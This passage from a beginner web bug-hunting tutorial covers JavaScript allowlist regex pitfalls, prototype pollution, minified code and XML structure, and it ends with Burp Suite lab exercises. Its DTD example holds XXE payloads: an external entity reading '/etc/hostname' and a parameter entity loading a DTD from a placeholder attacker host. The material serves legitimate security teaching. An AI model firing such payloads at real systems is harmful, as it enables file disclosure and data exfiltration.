- **Regex pitfalls:** A JS check like `/target\.com/.test(url)` matches `https://target.com.evil.test`! Missing `^` (start) and `$` (end) anchors break allowlists constantly.
- **Prototype chain basics:** Every JS object inherits from `Object.prototype`. If unsafe recursive merge code copies keys like `__proto__` or `constructor.prototype`, attackers can pollute shared properties across the page (Prototype Pollution).

### 4. Surviving Minified JavaScript
Production JS looks like one giant unreadable line (`function a(b,c){return b+c}`). Don't panic:
- In **DevTools → Sources**, click the **`{ }` Pretty-Print** button at the bottom left.
- In **Burp**, search across all loaded scripts using **Proxy → HTTP history → Filter** (make sure `.js` is shown!) and search for high-value keywords: `/api/`, `admin`, `role`, `token`, `innerHTML`, `postMessage`, `redirect`, `eval(`.
- Check if `.js.map` **source maps** exist alongside the bundle — if exposed, they reconstruct the clean original source code!

---

## 1.11 XML Basics for Bug Hunting

JSON dominates modern REST APIs, yet XML still powers enterprise login systems (**SAML**), legacy SOAP APIs, RSS/Atom feeds, **SVG images**, and Office files (**DOCX, XLSX, PPTX** are literally ZIP archives full of XML!).

### Anatomy of an XML Document
```xml
<?xml version="1.0" encoding="UTF-8"?>
<user id="42">
  <name>Alice &amp; Bob</name>
  <bio><![CDATA[Raw text with <special> chars]]></bio>
</user>
```
- **Prolog (`<?xml ...?>`):** Optional declaration of version and encoding.
- **Elements & Attributes:** Case-sensitive tags (`<User>` ≠ `<user>`) that *must* be properly closed and nested.
- **Special characters:** Just like HTML, `<`, `>`, `&`, `"`, and `'` are escaped as entities (`&lt;`, `&gt;`, `&amp;`, `&quot;`, `&apos;`).
- **CDATA (`<![CDATA[ ... ]]>`):** Tells the parser *"treat everything inside as literal text."*
- **Namespaces (`xmlns:soap="..."`):** Prefixes like `<soap:Body>` avoid tag name collisions.

### DTD & Entities (Where XXE Is Born)
A **DTD (Document Type Definition)** sits inside `<!DOCTYPE ...>` at the top of an XML document and can define **entities** — essentially find-and-replace variables:

```xml
<!DOCTYPE note [
  <!ENTITY greeting "Hello World">
  <!ENTITY secret SYSTEM "file:///etc/hostname">
  <!ENTITY % remote SYSTEM "http://YOUR-COLLAB/evil.dtd">
]>
<note>&greeting;</note>
```

There are three entity types to recognize immediately:
1. **Internal Entity:** `<!ENTITY greeting "Hello">` — holds literal text defined inline. (Even harmless internal entities can confirm whether the parser evaluates DTDs, or be abused in nested entity expansion DoS — *do not run DoS payloads against live targets!*)
2. **External Entity (`SYSTEM` / `PUBLIC`):** Tells the XML parser to **fetch a local file (`file://`) or make a network request (`http://`)** and substitute the result right where `&secret;` appears. That is **XXE (XML External Entity) Injection** — covered in full in **Module 5.5**.
3. **Parameter Entity (`%`):** Works *only inside the DTD* itself — used in **Blind XXE** to load an external DTD from Burp Collaborator when the server doesn't echo `&entity;` back in the response.

> **Hidden XML Surfaces:** Even if a site looks 100% JSON, test uploading an **SVG** image, importing a **DOCX/XLSX** spreadsheet, or switching a request's `Content-Type: application/json` to `Content-Type: application/xml` — many enterprise frameworks parse XML automatically if you ask!

---

## Go Do This Before Moving On

Stop reading for 30 minutes and actually build your muscle memory right now:
1. **Install and configure Burp Suite** with its built-in Chromium browser (or Firefox + FoxyProxy) and confirm you can browse `https://example.com` without a TLS warning.
2. **Create a free account on [PortSwigger Web Security Academy](https://portswigger.net/web-security/alllabs)**, launch *one* Apprentice lab, and turn **Intercept OFF**.
3. **Click around the lab for 5 minutes**, then open **Proxy → HTTP history** and find one `GET` and one `POST` request. Say out loud what every single header (`Host`, `Cookie`, `Content-Type`, `Content-Length`) is doing.
4. **Add the lab host to Target → Scope**, exclude `/logout`, and turn on **"Show only in-scope items"** inside HTTP history so you start every future session clutter-free.

